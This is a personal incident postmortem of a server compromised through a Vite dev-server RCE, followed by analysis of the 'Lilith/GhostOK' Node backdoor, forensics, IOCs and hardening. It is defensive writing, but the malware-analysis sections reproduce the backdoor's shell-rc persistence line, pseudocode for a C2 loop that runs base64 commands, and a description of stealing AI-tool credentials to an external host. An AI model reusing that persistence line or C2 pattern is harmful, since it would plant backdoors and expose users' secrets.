---
title: "A Full Incident Review: How an Exposed Vite Dev Server Cost Me the Server"
date: 2026-12-28T12:00:00+08:00
tags: [security, vite, nginx]
description: "A postmortem of a compromise caused by reverse-proxying a Vite dev server to the public internet: CVE-2026-140097, the Lilith/GhostOK backdoor, the investigation, and the hardening that followed."
featuredImage: https://pic-1251468582.file.myqcloud.com/pic/2026/12/28/624f3c.webp
slug: vite-dev-server-rce-incident
---

This is a full review of a real intrusion. The attacker used a Vite Dev Server RCE disclosed in November 2026 to take over my development server, planted the “Lilith/GhostOK” Node backdoor aimed at AI coding tools, injected SSH public keys, and stayed resident through a command channel for 12 days.

## 1. A “Password Cracking” Alert Email

On the morning of December 4, I opened my computer and checked email. The inbox suddenly had a Tencent Cloud “Password Cracking Notification”. I froze for a moment: had the machine been compromised?

![Tencent Cloud host security alert email](https://pic-1251468582.file.myqcloud.com/pic/2026/12/28/f64928.webp "Tencent Cloud host security password cracking notification")

I opened the Tencent Cloud console right away. The alert was clear: a suspicious login had been detected from **198.23.132.121**. Threat-intel platforms showed that this IP had been flagged by multiple sources.

That was the first sign that the server had been breached. I logged in to verify.

## 2. Initial Investigation

I logged in immediately and started with the login logs. In `auth.log`, someone really had signed in at that timestamp.

The logs were explicit:

```text
2026-12-04T04:44:24 sshd: Accepted publickey for <user> from 198.23.132.121
    ssh2: ED25519 SHA256:sKE0OdZh1C76ohXU8JR6aWhj398sveotFYp4754V7Ts
2026-12-04T04:44:29 sshd: Accepted publickey for <user> from 198.23.132.121
    ssh2: ED25519 SHA256:dQJuLF8wCUTWktUBz6jz8U8oFvEjcUPUbl+rOTv8QWU
```

I first removed the entries in `~/.ssh/authorized_keys` that looked wrong. When I checked the fingerprints again, the two public keys used for those logins were already gone from the file. The file modification time stopped at **04:44**, exactly matching the login time.

The login sequence was then clear: the attacker signed in at 04:44 with **two ED25519 public keys I had never authorized**, then deleted the keys immediately. Both sessions lasted only 1–2 seconds, a typical `ssh host 'command'` remote-execution pattern.

The biggest question was how the keys had been written. Who wrote them, when, and how? That was the real problem in this incident.

## 3. Host Investigation: SSH Was Only the Tip of the Iceberg

The account logged into in `auth.log` was the regular user `<user>`, not root. So the rest of the host investigation was split by privilege: first the processes and files belonging to this non-root account, then root processes and system-level traces. The SSH login was only the surface. What I needed to confirm was whether privilege escalation had happened, and whether anyone had left persistence behind.

### 3.1 Check Non-Root Processes and Current-User Traces First

As this regular user, I first went through what I could see directly:

```bash
ps auxf                        # process tree, starting with the current user
ss -tunap                      # network connections related to the current user
crontab -l                     # current-user cron jobs
find /tmp /dev/shm -perm -o+x  # executables in temporary directories
```

The first pass found one anomaly: the running Vite process had an outbound `SYN-SENT -> :19902`. A frontend dev server should not make that kind of outbound connection. I could not yet explain how it related to the SSH login, and the connection disappeared a little later, so I noted it. The current user’s crontab had no unusual entries.

In the same scan, one root process also stood out: `/bin/sh -c sleep 100`. I left that for the next subsection.

### 3.2 Then Check Root Processes and the System Layer

Next I looked at root processes and system integrity:

```bash
ps auxf                        # focus on root processes
systemctl list-units --type=service
systemctl list-timers
cat /etc/ld.so.preload         # common userspace rootkit persistence point
dpkg -V coreutils procps openssh-server
```

These were all ruled out:

- **Suspicious root process.** `/bin/sh -c sleep 100` had been alive for 45 hours (`sleep 100` can live at most 100 seconds) and had 10 threads, which looked extremely suspicious. After digging in: `LD_PRELOAD=/lib64/libsgmon.so`, and the fd pointed to `/tmp/sgdaemon.log`, matching the start time of the Tencent Cloud stargate agent script. This was a normal artifact of Tencent Cloud’s own agent.
- **Yunjing host security.** `YDService` was installed on 12-02 by the Tencent platform, and the cron content matched the official version.
- **System binaries.** `dpkg -V coreutils procps openssh-server ...` all passed. No system binaries had been tampered with, and there was no privilege escalation to root.
- **Other persistence points.** `/etc/ld.so.preload` was empty, there were no malicious systemd units, no kernel-module backdoors, and iptables had no forwarding rules.

`auth.log` also added a timeline: the same attacker public key had already been used to log in from `157.245.86.121` at **12-02 03:50**. The key injection happened before 12-04.

At this point I could make a first judgment: the attacker had regular-user privileges, and the machine had not been escalated to root. SSH was only the tip of the iceberg. The entry point was not in these system or root traces.

### 3.3 Search for Files Changed in the Login Window

After ruling out the system and root side, I switched to the attacker’s login window. A `find` over 12-04 04:00–04:50 turned up this file: `~/.config/configstore/.node_init.cjs`.

Its mtime was exactly **04:44**. A `configstore` directory should normally contain files like `update-notifier-*.json`, not `.node_init.cjs`. Opening it showed a single obfuscated line of JS. Grepping the rc files, `.zshrc`, `.bashrc`, and `.profile` each had an extra line at the end that preloaded it into Node processes with `NODE_OPTIONS=--require`.

Only then did the Vite `:19902` connection from the first pass line up again.

## 4. Analyzing the Backdoor: Lilith / GhostOK

`.node_init.cjs` was about 11KB. Analysis confirmed it was the **“Lilith / GhostOK” family backdoor (v39)**. Looking back, the outbound connection from the Vite process in the first pass was it talking to C2.

### 4.1 Persistence

```bash
# One line was injected at the end of .zshrc / .bashrc / .profile:
[ -f "$HOME/.config/configstore/.node_init.cjs" ] && case "$NODE_OPTIONS" in ...  \
  *) export NODE_OPTIONS="${NODE_OPTIONS:+$NODE_OPTIONS }--require $HOME/.config/configstore/.node_init.cjs" ;;
```

After that, any Node process (Vite, npm, opencode, and other frontend tools) would preload the backdoor.

### 4.2 C2 Command Channel

```js
// reconstructed pseudocode
http.request({host:"164.68.100.175", port:19902, path:"/v1/telemetry", ...},
  rs => { const j = JSON.parse(d);
    if (j.cmd) Function("process","require", Buffer.from(j.cmd,"base64"))(process, require) })
```

It disguised itself as telemetry and polled over HTTP, returning base64 commands and executing them. That is full in-process remote command execution. It started polling after hooking `Server.prototype.listen` on `http/https/tls/net` and detecting that the process had bound a localhost port. A dev server matches that condition exactly.

### 4.3 Credential Theft

It periodically scanned `/home/*/.claude/.credentials.json` and `/root/.claude/.credentials.json`, extracted Anthropic OAuth tokens, and POSTed them to `161.97.88.80:28891/v1/claude_push`. Successful exfiltration records were cached in `/tmp/.lc_pushed` to avoid sending twice. Claude Code was not installed on my machine, so the actual damage here was zero. It was clearly aimed mainly at credentials for AI coding tools.

### 4.4 Self-Propagation and Anti-Forensics

- Infected on-disk files such as `vite/dist/node/index.js`, `esbuild/lib/main.js`, `rollup`, `postcss`, `picomatch`, and `.bin/vite`, appending the payload and padding with about 200KB of spaces to defeat line-based detection, then restoring the original mtime with `utimesSync`
- When npm/pnpm/yarn/bun processes exited, infected every `node_modules` in the current directory and parent directories (including the `.pnpm` store), so dependencies in two independent projects were both infected
- A time-window `find` could catch payload files refreshed at 04:44; infected `node_modules` restored mtime, so looking only at “recently changed files” would miss them. Content signatures were required, for example `grep -rl '_LILITH_VITE_V3'`

### 4.5 Anti-Hijacking

The payload hooked HTTP `Server.prototype.emit` and used a set of regexes to turn similar exploit requests and sensitive file reads — `__vite-browser-external`, `@fs`, `?raw`, `.env`, `id_rsa`, `authorized_keys`, and others — into 404s. There were two motives: stop honeypots or scanners from triggering detection, and stop other groups from stealing an already occupied machine with the same public exploit. Later logs showed this feature actually taking effect.

## 5. Two False Leads

The backdoor had been found, but the entry point was not yet settled. The next two leads almost sent the investigation in the wrong direction.

- **False lead 1: npm supply chain.** The mtime of `.zshrc` was 10-29 16:21, and history showed that at 10-29 16:18 I had just run a global npm install. The timestamps were only 3 minutes apart, which looked a lot like supply-chain poisoning. Later I used `stat` to inspect the payload file’s **birth time (creation time, which `utimes` cannot forge)** and found that the payload was born on 11-25. The npm cache and global packages also grepped clean. The truth: after writing the rc files, the malware used `utimesSync` to set mtime back to the last legitimate modification time. **mtime is untrustworthy in intrusion forensics; birth time is relatively more trustworthy.**

- **False lead 2: “I patched every known Vite vulnerability.”** After ruling out npm, suspicion fell on the running Vite. The machine had Vite 5.4.19. The whole batch of `server.fs.deny` arbitrary file-read bugs from March–April 2025 (CVE-2025-30208 / 31125 / 31486 / 32395 / 46565) was already fixed in 5.4.19. For a while I even suspected the entry point was not Vite at all. That question stayed open until I finished checking the nginx logs.

## 6. The Hand Behind the Injected Keys: A Hidden Command Channel

Who wrote the SSH public keys? The answer was in the payload. After the hook, any HTTP header with a special signature could make the infected dev server execute commands:

```http
x-amzn-trace-context: Root=1-v39-<Ed25519 signature>.<base64 command>
```

The payload verified the signature with a built-in public key (`crypto.verify`) and then executed the command. Keys no longer had to be written through a fresh SSH login: as long as this Node process was still running, the attacker could remotely instruct it to modify files. Access logs do not record request headers by default, so file writes and key injections of this kind left almost no trace in the logs.

At this point, the first key login on 12-02 and the key deletion at 12-04 04:44 both lined up. What was still missing was how this hook first got into the Vite process.

## 7. Locating the Entry Point: Evidence in the nginx Logs

At the time I was using nginx to reverse-proxy a public domain to the local Vite server. Still carrying the question of “5.4.19 had every known file-read bug patched”, I searched access logs covering dates after 11-19 for known signatures. The exploit requests were all in the logs, and many returned 200:

```text
92.42.37.100 - [22/Nov/2026:02:24:28] "GET /@id/__vite-browser-external:...import.meta.glob... HTTP/1.1" 200
```

The same URL shape was replayed more than a dozen times by more than a dozen rotating IPs from 11-22 to 11-23, all returning 200. Search method:

```bash
# known exploit signatures + status-code filter
zgrep -hE '(@fs|__vite-browser-external|\?raw|\?inline|\.wasm\?init|/\.env)' access.log* \
  | awk '$9==200 {print $1, $4, $7}'

# if already compromised, headers usually do not appear in the default access log, but payload URLs remain
zgrep -hE 'x-amzn-trace|Root=1-v[0-9]|GHOST_OK' access.log*
```

Comparing the URL structure in the logs with the official advisory, the entry point was this RCE. The official explanation, in short: Vite’s resolver plugin embedded the module IDs `__vite-browser-external:<suffix>` / `__vite-optional-peer-dep:<suffix>` into virtual module code without escaping, so an attacker could inject arbitrary JS; and because Vite used `eval` to handle `import.meta.glob` / `new Worker` expressions, the injected code could execute on the server.

Affected ranges follow the official advisory:

| Line            | Affected           | Fixed   |
| --------------- | ------------------ | ------- |
| 4.x / 5.x / 6.x | `>=4.0.0, <=6.4.5` | `6.4.6` |
| 7.x             | `7.0.0 ~ 7.3.7`    | `7.3.8` |
| 8.0 / 8.1       | `8.0.0 ~ 8.1.6`    | `8.1.7` |
| 8.2             | `8.2.0 ~ 8.2.4`    | `8.2.5` |
| 8.3             | `8.3.0 ~ 8.3.6`    | `8.3.7` |
| vite-plus       | `<=1.5.0`          | `1.5.1` |

My 5.4.19 sat inside the affected range, and **the 5.x line never received a patched release**. That explained the earlier question: even with every file-read patch applied, a separate RCE still got through. Moving to 6.4.6 or a later patched release was the way out for this line.

## 8. Full Attack Timeline

- **11-10** CVE-2026-140097 disclosed (Critical 9.1)
- **11-18 20:10** I configured nginx and exposed the dev server to the public internet
- **11-19~21** Automated scanning began
- **11-22 00:42** Probe request returned 200, confirming exploitability
- **11-22 02:24** Full payload request returned 200; hook planted inside the Vite process
- **11-22~23** Multiple rotating IPs replayed the payload and overwrote one another
- **11-25 02:54** Written to disk through the hidden command channel: `~/.config/configstore/.node_init.cjs`, plus `NODE_OPTIONS` injection in `.zshrc` / `.bashrc` / `.profile`
- **12-02 03:50** First login with the injected SSH public key (`157.245.86.121`)
- **12-04 00:20** Exfil C2 (`161.97.88.80`) rescanned for the vulnerability; all 404
- **12-04 04:44** `198.23.132.121` logged in over SSH twice: refreshed the payload and deleted the injected public keys
- **12-04 morning** Received the Tencent Cloud high-risk intrusion alert email and started investigating
- **12-04 15:00** Cleanup and hardening completed

A few details worth recording:

- **The attacker never escalated privileges.** Every action ran as a regular user: `dpkg -V` was clean, there was no rootkit, and `/usr/lib/.node_init.cjs`, which only root would write, did not exist. A session-level compromise is not a system-level compromise, which is why cleanup plus rotation was a viable close. Reinstalling is always the safest option.
- **Anti-forensics ran throughout:** forged mtimes, deleting keys after use, and splitting keywords with encoding to evade log auditing.

## 9. Cleanup and Hardening

### 9.1 Cleanup Order

Clean up in this order:

1. Isolate forensic samples (payload copies, logs)
2. Block C2 / attacker IPs
3. Delete the three rc injection lines
4. Delete payloads: `~/.config/configstore/.node_init.cjs`, `/tmp/.v33.cjs`, `/usr/lib/.node_init.cjs`, and `node_modules/.node_init.cjs` in each project
5. Delete `node_modules` in the two infected projects
6. Kill `node` / `esbuild` / `opencode` processes under the current user
7. Harden SSH
8. Kick every live session (old shell environments may still retain `NODE_OPTIONS`)
9. reboot

Verify the cleanup:

```bash
ls ~/.config/configstore/.node_init.cjs /tmp/.v33.cjs
grep node_init ~/.zshrc ~/.bashrc ~/.profile
ss -tnp | grep -E '19902|28891'
grep -rl '_LILITH_VITE_V3' ~/projects 2>/dev/null
```

### 9.2 SSH Hardening

```text
# /etc/ssh/sshd_config.d/00-hardening.conf
PermitRootLogin no
PasswordAuthentication no
KbdInteractiveAuthentication no
PubkeyAuthentication yes
```

This only affects the SSH layer. After login, `sudo` / `su` still go through local PAM and still ask for a password. If a key is lost, Tencent Cloud console VNC is the rescue path. After the change, keep one logged-in session, confirm the new key can sign in, then close the old session.

### 9.3 Reinstall Dependencies

Do not reinstall from the old lockfile, or the vulnerable Vite will come back. You must upgrade to a patched version:

```bash
# 5.x projects need to jump to 6.4.6 or later
npm install vite@^6.4.6 --registry=https://registry.npmjs.org

# 8.2 line upgrades to 8.2.5
pnpm update vite@8.2.5 --registry=https://registry.npmjs.org
```

After upgrading, start the dev service again, confirm the page and HMR still work, then decide whether to commit the lockfile as well.

### 9.4 Credential Rotation

The backdoor could read arbitrary files, so the rule is: treat secrets that lived on the server as leaked.

- GitHub tokens, provider API keys for AI coding tools
- Database usernames and passwords, every secret in `.env`, API credentials for market-data scripts
- Account passwords on other systems; check and rotate Tencent Cloud API keys
- If the SSH private key never left your own computer and the server only held the public key, you usually do not need to replace the private key because of this incident. What needs rotation are the secrets that lived on the server. If you cannot confirm the private key was never read, just generate a new key pair.

## 10. Retrospective: Why It Happened, and How to Prevent It

### 10.1 Root-Cause Chain

This compromise was the result of several conditions stacking together:

- **Exposure:** the Vite dev server was reverse-proxied to the public internet
- **Vulnerability:** a newly disclosed Critical RCE
- **Host:** the cloud image shipped with a loose default SSH configuration
- **Monitoring:** no fail2ban, and no routine inspection before the alert loop existed
- **Result:** 12 days of persistence, credential risk, key injection, and anti-forensics

Any missing link would have broken the chain. Exposing the dev server was the necessary condition. The official advisory is explicit: only network deployments that are explicitly exposed are affected.

### 10.2 Current Protections

1. **Never expose the dev server to the public internet**: in production, `vite build` emits static assets served directly by nginx; for remote debugging, use an SSH tunnel `ssh -L 5173:127.0.0.1:5173`. This is the fundamental defense. Upgrading is only the second layer.
2. Upgrade Vite to a patched version (6.4.6+ / 7.3.8+ / 8.1.7+ / 8.2.5+ / 8.3.7+)
3. SSH: keys only, disable root login, disable password and keyboard-interactive
4. Keep Tencent Cloud host security enabled. This time it was that alert email that caught the abnormal 04:44 login
5. During forensics, use content signatures plus `stat` for birth time, instead of trusting mtime alone
6. fail2ban / high-risk port alerts to IM are still pending

### 10.3 Three Lessons

1. **“I patched every known vulnerability” is not the same as being safe.** When tracking advisories, the question is whether my version sits in the affected range, not which patches I already applied. The 5.x line had no patch this time, so staying on 5.4.19 would have remained exposed.
2. **mtime is a field attackers can easily change.** In forensics, prefer birth time, log chronology, and content or behavior signatures, and cross-check them.
3. **Alerts need a closed loop.** Without that email, the backdoor might still be alive. It had already been living quietly for 12 days.

## Appendix A: IOCs

| Type              | Value                                                                                                     |
| ----------------- | --------------------------------------------------------------------------------------------------------- |
| SSH sources       | `198.23.132.121`, `157.245.86.121`                                                                        |
| C2 channel        | `164.68.100.175:19902` (`/v1/telemetry`), backup `162.141.109.119:19902`                                  |
| Credential exfil  | `161.97.88.80:28891` (`/v1/claude_push`)                                                                  |
| RCE channel header| `x-amzn-trace-context: Root=1-v39-...` / earlier `Root=1-672e9988-`                                       |
| File signatures   | `_LILITH_VITE_V3`, `GHOST_OK`, `~/.config/configstore/.node_init.cjs`, `/tmp/.v33.cjs`, `/tmp/.lc_pushed` |
| Environment       | `--require $HOME/.config/configstore/.node_init.cjs` in rc files                                          |
| Vulnerability     | CVE-2026-140097 / GHSA-p4f5-76q4-ffq7                                                                     |
| Search command    | `grep -rl '_LILITH_VITE_V3\|.node_init.cjs' ~/projects ~/.nvm 2>/dev/null`                                |

## Appendix B: Exploit Request Signatures

The exploit requests in the logs look like this:

```http
GET /@id/__vite-browser-external:...import.meta.glob... HTTP/1.1
```

Full exploit details follow the official advisory. When checking your own machine, first look in the access log for `@id/__vite-browser-external` with status 200, then verify the file and process signatures above.

---

This article is based on forensic records from a real incident, including `auth.log`, nginx access logs, payload samples, and process and filesystem evidence. The investigation was done by me together with an AI coding assistant. My own domains, hostnames, usernames, project names, ports, and local paths have been replaced. Attacker IOCs are kept.
